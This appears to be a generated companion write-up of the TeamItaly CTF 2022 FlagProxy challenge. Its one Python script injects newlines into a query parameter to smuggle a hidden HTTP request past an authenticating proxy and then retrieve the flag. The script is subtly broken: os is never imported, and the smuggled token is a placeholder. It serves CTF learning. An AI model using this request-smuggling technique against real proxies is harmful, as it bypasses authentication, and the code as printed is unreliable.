# TeamItaly CTF 2022

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-302727A93AF95704`
> Repository: TeamItaly/TeamItalyCTF-2022
> Original path: FlagProxy/README.md
> Source: https://github.com/TeamItaly/TeamItalyCTF-2022/blob/56f6d1c2a951132080269782c451692150518d44/FlagProxy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TeamItalyCTF 2022
**Difficulty:** 

## Description

I just added authentication to my flag service (server-back) thanks to a proxy (server-front), but a friend said it's useless...

## Concept

I just added authentication to my flag service (server-back) thanks to a proxy (server-front), but a friend said it's useless...

## Objective

Reproduce the documented solution for TeamItaly CTF 2022 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
import requests
import random
import string

URL = os.environ.get("URL", "http://flag-proxy.challs.teamitaly.eu")

token = ''.join(random.choice(string.ascii_uppercase + string.digits) for _ in range(20))

payload = 'AAAA\n'
payload += 'Content-Length: 0\n'
payload += 'Connection: keep-alive\n'
payload += '\n'
payload += f'GET /add-token?token=<REDACTED_SECRET> HTTP/1.0\n'
payload += 'Host: localhost'

response = requests.get(f"{URL}/flag", params={'token': payload})

print(response.text)

response = requests.get(f"{URL}/flag", params={'token': token})

print(response.text)
```

## Source

- Repository: `TeamItaly/TeamItalyCTF-2022`
- Path: `FlagProxy/README.md`
- Commit: `56f6d1c2a951132080269782c451692150518d44`
- URL: https://github.com/TeamItaly/TeamItalyCTF-2022/blob/56f6d1c2a951132080269782c451692150518d44/FlagProxy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
